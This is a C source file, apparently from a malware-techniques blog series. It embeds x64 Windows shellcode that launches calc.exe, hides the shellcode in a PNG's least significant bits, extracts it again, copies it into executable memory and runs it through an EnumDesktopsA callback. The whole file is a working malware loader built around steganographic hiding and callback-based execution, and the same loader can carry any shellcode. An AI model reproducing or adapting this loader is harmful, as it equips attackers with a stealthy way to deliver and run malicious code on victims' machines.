// https://cocomelonc.github.io/malware/2025/02/24/malware-tricks-45.html

#include <stdio.h>
#include <stdlib.h>
#include <windows.h>

unsigned char my_payload[] =
"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x2e\x65\x78\x65\x00";

//unsigned char my_payload[] =
//"\x65\x00\x78";



#define PNG_HEADER_SIZE 8
#define MAX_PAYLOAD_SIZE 1024

void hide_payload_in_png(const char* input_png, const char* output_png, unsigned char* payload, size_t payload_size) {
    FILE* in = fopen(input_png, "rb");
    FILE* out = fopen(output_png, "wb");

    if (!in || !out) {
        printf("failed to open input/output files. :(\n");
        return;
    }

    unsigned char header[PNG_HEADER_SIZE];
    fread(header, 1, PNG_HEADER_SIZE, in);
    fwrite(header, 1, PNG_HEADER_SIZE, out);


    // We are iterating over the images bytes, for each byte of the image,
    // we will use, the last bit (LSB) of the current byte to hide the next bit of the payload
    // So at the end, we have an image where, if we iterate each byte,
    // we can extract the shellcode bits in the last bit of each image byte
    size_t bit_index = 0, byte;
    while ((byte = fgetc(in)) != EOF) {
        if (bit_index / 8 < payload_size) {
            byte = (byte & 0xFE) | ((payload[bit_index / 8] >> (7 - (bit_index % 8))) & 1); // Extracts a single bit from the payload in MSB-to-LSB order, based on the current bit_index.
            bit_index++;
        }
        fputc(byte, out);
    }

    fclose(in);
    fclose(out);
    printf("payload hidden inside PNG successfully: %s :)\n", output_png);
}

void extract_payload_from_png(const char* png_file, unsigned char* extracted_payload, size_t payload_size) {
    FILE* in = fopen(png_file, "rb");
    if (!in) {
        printf("failed to open PNG file for extraction. :(\n");
        return;
    }

    fseek(in, PNG_HEADER_SIZE, SEEK_SET);


    // Here we are extracting each LSB bit of each byte of the image, where our payload is hidden
    size_t bit_index = 0, byte;
    while ((byte = fgetc(in)) != EOF && bit_index / 8 < payload_size) {
        extracted_payload[bit_index / 8] |= (byte & 1) << (7 - (bit_index % 8));
        bit_index++;
    }

    fclose(in);
    printf("payload extracted from PNG successfully! :)\n");
}

int main() {
    const char* input_png = "image.png";
    const char* output_png = "stego.png";
    unsigned char extracted_payload[MAX_PAYLOAD_SIZE] = { 0 };

    hide_payload_in_png(input_png, output_png, my_payload, sizeof(my_payload));
    extract_payload_from_png(output_png, extracted_payload, sizeof(my_payload));

    printf("decrypted payload: ");
    for (int i = 0; i < sizeof(extracted_payload); i++) {
        printf("%02x ", extracted_payload[i]);
    }
    printf("\n\n");

    LPVOID mem = VirtualAlloc(NULL, sizeof(extracted_payload), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    RtlMoveMemory(mem, extracted_payload, sizeof(extracted_payload));
    EnumDesktopsA(GetProcessWindowStation(), (DESKTOPENUMPROCA)mem, (LPARAM)NULL);

    return 0;
}
